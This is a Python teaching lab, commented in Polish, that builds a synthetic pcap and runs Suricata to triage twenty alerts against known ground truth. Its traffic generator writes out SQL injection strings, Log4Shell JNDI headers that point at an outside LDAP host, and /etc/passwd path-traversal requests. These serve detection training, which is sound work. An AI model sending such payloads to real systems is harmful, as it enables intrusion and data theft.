"""Lab 28/03: triage 20 alertów Suricaty 8.0.8 na podstawie EVE JSON (alert + http/dns/tls/fileinfo/flow tego samego ruchu).

Pcap jest syntetyczny (ns28_wspolne/pcapgen.py), treści „ataków” to tylko tekst w żądaniach. Każdy alert ma z góry znaną prawdę.
Porównujemy trzy sposoby: kolejność według severity, decyzję z samego alertu i decyzję z kontekstem. Osobno: skład zestawu ET Open.
Uruchom (po source env.sh): python ns28_03_eve_lab.py [--json] [--out katalog]
"""
import io
import json
import os
import random
import re
import shutil
import sys
import tarfile
import tempfile
import urllib.request
from collections import Counter, defaultdict
from datetime import datetime, timezone
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
HERE = Path(__file__).resolve().parent
sys.dont_write_bytecode = True
sys.path[:0] = [str(HERE), str(HERE / "ns28_wspolne")]
from ns28_docker import sh  # noqa: E402
from pcapgen import Pcap, tls  # noqa: E402

SUR = "jasonish/suricata:8.0.8"
ET = "https://rules.emergingthreats.net/open/suricata-8.0.0/emerging.rules.tar.gz"
T0 = datetime(2026, 12, 14, 8, tzinfo=timezone.utc).timestamp()
WWW, APP, BAZA, SKANER, MON, LB, DNS, INTRA = (f"10.28.3.{x}" for x in (80, 21, 12, 5, 6, 4, 53, 30))
LAPY = {"lap-kasia": "10.28.3.101", "lap-olek": "10.28.3.102", "poczta": "10.28.3.25"}
I, P_, F_, L_, K, S_ = "incydent", "próba bez skutku", "fałszywy alarm", "legalne", "zła konfiguracja", "bez znaczenia"


def zadanie(m, u, host, ua="Mozilla/5.0", extra="", tresc=b""):
    h = f"{m} {u} HTTP/1.1\r\n" + (f"Host: {host}\r\n" if host else "") + f"User-Agent: {ua}\r\nAccept: */*\r\n{extra}"
    return (h + (f"Content-Length: {len(tresc)}\r\n" if tresc else "") + "\r\n").encode() + tresc


def odp(kod, tresc, typ="application/json"):
    return f"HTTP/1.1 {kod} X\r\nServer: nginx\r\nContent-Type: {typ}\r\nContent-Length: {len(tresc)}\r\n\r\n".encode() + tresc


def ruch(plik):
    R = random.Random(2803)
    P, praw = Pcap(R, snap=1600), {}

    def http(t, c, s, req, resp, nr=None, port=80):
        sp = P.port()
        P.sesja(t, c, s, port, [(0, "c", req), (0.03, "s", resp)], sp=sp)
        for n in nr or []:
            praw[n] = (c, sp)
    js = lambda n: b'{"wynik":"' + b"x" * n + b'"}'
    for k in range(150):                                   # zwykły ruch sklepu
        http(T0 + R.uniform(0, 7000), f"192.0.2.{R.randint(1, 250)}", WWW, zadanie("GET", R.choice(["/", "/api/produkty", "/szukaj?q=java"]), "sklep.example"), odp(200, js(R.randint(1500, 4000))))
    q = "/api/produkty?id=1%20UNION%20SELECT%20login,haslo%20FROM%20konta"
    http(T0 + 300, "203.0.113.10", WWW, zadanie("GET", q, "sklep.example"), odp(400, js(60)), [1])
    http(T0 + 420, "203.0.113.11", WWW, zadanie("GET", "/raport?rok=2025%20UNION%20ALL%20SELECT%20*%20FROM%20konta", "sklep.example"), odp(200, js(1_400_000)), [2])
    http(T0 + 600, "192.0.2.44", WWW, zadanie("GET", "/szukaj?q=student%20union%20select%20committee", "sklep.example"), odp(200, js(2600)), [3])
    jn = lambda ip: "X-Api-Version: ${jndi:ldap://%s:1389/a}\r\n" % ip
    http(T0 + 900, "203.0.113.20", WWW, zadanie("GET", "/", "sklep.example", extra=jn("203.0.113.20")), odp(200, js(2100)), [4])
    http(T0 + 1200, "203.0.113.21", APP, zadanie("GET", "/api/stan", "api.sklep.example", extra=jn("203.0.113.21")), odp(200, js(90)), [5])
    sp = P.port()
    P.sesja(T0 + 1201.2, APP, "203.0.113.21", 1389, [(0, "c", bytes.fromhex("300c020101600702010304008000")), (0.02, "s", bytes.fromhex("300c02010161070a010004000400"))], sp=sp)
    praw[6] = (APP, sp)
    http(T0 + 1500, "203.0.113.30", WWW, zadanie("GET", "/pobierz?plik=/etc/passwd", "sklep.example"), odp(404, js(40)), [7])
    http(T0 + 1530, "203.0.113.30", WWW, zadanie("GET", "/eksport?szablon=/etc/passwd", "sklep.example"), odp(200, b"root:x:0:0:root:/root:/bin/bash\napp:x:1000:1000::/home/app:/bin/sh\n" * 12, "text/plain"), [8, 9])
    http(T0 + 1800, MON, WWW, zadanie("GET", "/zdrowie", "sklep.example", "curl/8.17.0"), odp(200, js(20)), [10])
    http(T0 + 2100, BAZA, "198.51.100.90", zadanie("GET", "/p/agent", "198.51.100.90", "curl/8.17.0"), odp(200, b"\x7fELF\x02\x01\x01" + bytes(9) + b"LAB" * 20000, "application/octet-stream"), [11, 12])
    P.sesja(T0 + 2130, BAZA, "198.51.100.90", 4443, [(0, "c", R.randbytes(90)), (0.1, "s", R.randbytes(70))] + [(60, "c", R.randbytes(40)) for _ in range(20)])
    http(T0 + 2400, LAPY["lap-kasia"], "192.0.2.80", zadanie("GET", "/instalator.exe", "aktualizacje.example"), odp(200, b"MZ" + bytes(58) + b"LAB" * 30000, "application/octet-stream"), [13])

    def dns(n, t, c, nazwa, **k):
        P.dns(t, c, DNS, nazwa, **k)
        praw[n] = (c, int.from_bytes(next(x for x in reversed(P.p) if x[2][26:30] == bytes(map(int, c.split("."))))[2][34:36], "big"))
    dns(14, T0 + 2700, LAPY["poczta"], "selektor202612.domenakluczdkimdlanewslettera.wysylka-partner-poczta.example", typ=16, odp=["v=DKIM1; k=rsa; p=MIIBLAB"])
    dns(15, T0 + 3000, LAPY["lap-olek"], "promocja-swieta.top", rcode=3)
    sp = P.port()
    P.sesja(T0 + 3300, LAPY["lap-olek"], INTRA, 8443, tls(R, "sklep-dev.test", 700, 4000), sp=sp)
    praw[16] = (LAPY["lap-olek"], sp)
    for k in range(60):                                    # skaner podatności w zgłoszonym oknie
        P.syn(T0 + 3600 + k * .2, SKANER, f"10.28.3.{60 + k}", 443, odp="RST")
    praw[17] = (SKANER, None)
    for k in range(14):                                    # zgadywanie haseł SSH: serwer przyjmuje tylko klucze i kończy sesję
        P.sesja(T0 + 4200 + k * 4, "203.0.113.60", WWW, 22, [(0, "c", b"SSH-2.0-Go\r\n"), (0.02, "s", b"SSH-2.0-OpenSSH_10.2\r\n"), (0.02, "c", R.randbytes(700)), (0.02, "s", R.randbytes(900))], koniec="RST")
    praw[18] = ("203.0.113.60", None)
    http(T0 + 4800, LB, WWW, zadanie("GET", "/zdrowie", None, "lb-check"), odp(200, js(20)), [19])
    http(T0 + 5100, LAPY["lap-kasia"], INTRA, zadanie("GET", "/faktury", "intranet.sklep.example", extra="Authorization: Basic a2FzaWE6bGFi\r\n"), odp(200, js(3000)), [20])
    return P.zapisz(plik), praw


PRAWDA = {1: (P_, "SQLi, odpowiedź 400"), 2: (I, "SQLi, odpowiedź 1,4 MB"), 3: (F_, "zwykłe wyszukiwanie"), 4: (P_, "JNDI, brak połączenia zwrotnego"), 5: (I, "JNDI, potem LDAP na zewnątrz"),
          6: (I, "LDAP do adresu atakującego"), 7: (P_, "passwd, odpowiedź 404"), 8: (I, "passwd, odpowiedź 200"), 9: (I, "treść passwd w odpowiedzi"), 10: (L_, "monitoring używa curl"),
          11: (I, "curl na serwerze bazy"), 12: (I, "program ELF na serwerze bazy"), 13: (L_, "instalator z serwera aktualizacji"), 14: (L_, "klucz DKIM sprawdzany przez pocztę"),
          15: (P_, "domena nie istnieje"), 16: (L_, "środowisko deweloperskie"), 17: (L_, "skaner w zgłoszonym oknie"), 18: (P_, "SSH bez udanego logowania"),
          19: (S_, "test zdrowia bez Host"), 20: (K, "hasło w HTTP w intranecie")}
ZNANE = {MON: "monitoring", SKANER: "skaner podatności", LB: "balanser", LAPY["poczta"]: "serwer poczty"}


def czas(s):
    return datetime.fromisoformat(s.replace("+0000", "+00:00")).timestamp()


def triage(a, eve, po_flow):
    """Prosty pomocnik analityka: zbiera fakty po flow_id i proponuje decyzję. Nie zna prawdy."""
    f, sid = po_flow[a["flow_id"]], a["alert"]["signature_id"]
    h = next((x["http"] for x in f if x["event_type"] == "http"), {})
    fl = next((x for x in f if x["event_type"] == "flow"), {}).get("flow", {})
    t, fakty = czas(a["timestamp"]), {"status": h.get("status"), "do_klienta": fl.get("bytes_toclient")}
    zrodlo = a["src_ip"] if a.get("direction") != "to_client" else a["dest_ip"]
    cel = a["dest_ip"] if a.get("direction") != "to_client" else a["src_ip"]
    nast = [x for x in eve if x["event_type"] == "flow" and x["src_ip"] == cel and x["dest_ip"] == zrodlo and 0 <= czas(x["flow"]["start"]) - t < 300]
    fakty["polaczenie_zwrotne"] = len(nast)
    if zrodlo in ZNANE:
        fakty["rola"] = ZNANE[zrodlo]
    if sid == 2800015:
        return K, fakty
    if sid == 2800014:
        return S_, fakty
    if zrodlo in ZNANE or sid == 2800011:
        return L_, fakty
    if sid in (2800005, 2800003, 2800007) or nast:
        return I, fakty
    if sid == 2800006:
        return (I if any(x["event_type"] == "alert" and x["alert"]["signature_id"] == 2800007 for x in f) else L_), fakty
    if sid == 2800008:
        return (L_ if h.get("hostname") == "aktualizacje.example" else I), fakty
    if sid == 2800010:
        return (P_ if any(x["event_type"] == "dns" and (x["dns"].get("rcode") == "NXDOMAIN") for x in f) else I), fakty
    if sid == 2800013:
        return P_, fakty
    if sid == 2800001 and h.get("status") == 200 and (fl.get("bytes_toclient") or 0) < 10_000 and " from " not in urllib.request.unquote(h.get("url", "")).lower():
        return F_, fakty
    if h.get("status") and h["status"] >= 400:
        return P_, fakty
    if sid in (2800001, 2800004):
        return I, fakty
    return P_, fakty


def et():
    with urllib.request.urlopen(ET, timeout=180) as r:
        t = tarfile.open(fileobj=io.BytesIO(r.read()), mode="r:gz")
    kat, wl, wyl, sev, klasy = Counter(), 0, 0, Counter(), Counter()
    for m in t.getmembers():
        if not m.name.endswith(".rules"):
            continue
        for ln in t.extractfile(m).read().decode("utf-8", "replace").splitlines():
            akt = ln.startswith("alert ")
            if not akt and not re.match(r"#\s?alert ", ln):
                continue
            wl += akt
            wyl += not akt
            if akt:
                kat[re.search(r'msg:"(?:ETPRO|ET|GPL|SURICATA)\s+([A-Z_0-9]+)', ln).group(1) if re.search(r'msg:"(?:ETPRO|ET|GPL|SURICATA)\s+([A-Z_0-9]+)', ln) else "INNE"] += 1
                if x := re.search(r"signature_severity (\w+)", ln):
                    sev[x.group(1)] += 1
                if x := re.search(r"classtype:\s*([\w-]+)", ln):
                    klasy[x.group(1)] += 1
    return {"wlaczonych": wl, "wylaczonych": wyl, "kategorie": kat.most_common(8), "signature_severity": sev.most_common(), "klasy": klasy.most_common(5)}


def main():
    wl = sys.argv[sys.argv.index("--out") + 1] if "--out" in sys.argv else None
    kat = Path(wl or tempfile.mkdtemp(prefix="ns2803_", dir=os.environ.get("LAB_TMP"))).resolve()
    kat.mkdir(exist_ok=True)
    try:
        w = {}
        w["pakietow"], praw = ruch(kat / "lab.pcap")
        for x in kat.glob("eve.json"):
            x.unlink()
        sh("docker", "run", "--rm", "--network", "none", "-v", f"{kat}:/d", "-v", f"{Path(__file__).with_suffix('')}:/lab:ro", "--entrypoint", "suricata", SUR,
           "--runmode", "single", "-k", "none", "-r", "/d/lab.pcap", "-l", "/d", "-S", "/lab/lab.rules", "--set", "vars.address-groups.HOME_NET=[10.28.3.0/24]")
        w["suricata"] = sh("docker", "run", "--rm", "--entrypoint", "suricata", SUR, "-V").strip()
        w.update(analiza([json.loads(x) for x in (kat / "eve.json").read_text(encoding="utf-8").splitlines()], praw))
        w["et_open"] = et()
    finally:
        if not wl:
            shutil.rmtree(kat, ignore_errors=True)
    if "--json" in sys.argv:
        print(json.dumps(w, ensure_ascii=False))
        return
    for k, v in w.items():
        if k == "alerty":
            for x in v:
                print(json.dumps(x, ensure_ascii=False))
        else:
            print(k, json.dumps(v, ensure_ascii=False))


def analiza(eve, praw):
    po_flow = defaultdict(list)
    for e in eve:
        if "flow_id" in e:
            po_flow[e["flow_id"]].append(e)
    al = sorted((e for e in eve if e["event_type"] == "alert"), key=lambda e: e["timestamp"])
    w = {"typy": dict(Counter(e["event_type"] for e in eve).most_common()), "alertow": len(al), "alerty": []}
    zajete = set()
    sidy = {1: 1, 2: 1, 3: 1, 4: 2, 5: 2, 6: 3, 7: 4, 8: 4, 9: 5, 10: 6, 11: 6, 12: 7, 13: 8, 14: 9, 15: 10, 16: 11, 17: 12, 18: 13, 19: 14, 20: 15}
    for a in al:
        kon = {(a["src_ip"], a.get("src_port")), (a["dest_ip"], a.get("dest_port"))}
        nr = next((n for n, (ip, sp) in praw.items() if n not in zajete and 2800000 + sidy[n] == a["alert"]["signature_id"] and ((ip, sp) in kon or (sp is None and ip == a["src_ip"]))), None)
        zajete.add(nr)
        d, f = triage(a, eve, po_flow)
        w["alerty"].append({"nr": nr, "sid": a["alert"]["signature_id"], "msg": a["alert"]["signature"][4:], "severity": a["alert"]["severity"], "prawda": PRAWDA[nr][0] if nr else None, "opis": PRAWDA[nr][1] if nr else None,
                            "decyzja": d, "fakty": f, "typy": sorted({x["event_type"] for x in po_flow[a["flow_id"]]})})
    z = w["alerty"]
    w["sev"] = {str(s): [sum(x["severity"] == s for x in z), sum(x["severity"] == s and x["prawda"] == I for x in z)] for s in (1, 2, 3)}
    w["zgodne"] = sum(x["decyzja"] == x["prawda"] for x in z)
    w["prawda"] = dict(Counter(x["prawda"] for x in z))
    p = next(e for e in al if e["alert"]["signature_id"] == 2800005)
    w["przyklad"] = {"alert": {k: p.get(k) for k in ("timestamp", "flow_id", "event_type", "src_ip", "src_port", "dest_ip", "dest_port", "direction")} | {"alert": {k: p["alert"].get(k) for k in ("action", "signature_id", "signature", "category", "severity")}},
                     "flow_id": [{"typ": x["event_type"], **({"url": x["http"].get("url"), "status": x["http"].get("status"), "length": x["http"].get("length")} if x["event_type"] == "http" else {}),
                                  **({"plik": x["fileinfo"].get("filename"), "size": x["fileinfo"].get("size")} if x["event_type"] == "fileinfo" else {}),
                                  **({"do_serwera": x["flow"]["bytes_toserver"], "do_klienta": x["flow"]["bytes_toclient"], "stan": x["flow"]["state"]} if x["event_type"] == "flow" else {}),
                                  **({"sid": x["alert"]["signature_id"]} if x["event_type"] == "alert" else {})} for x in po_flow[p["flow_id"]]]}
    return w


if __name__ == "__main__":
    main()
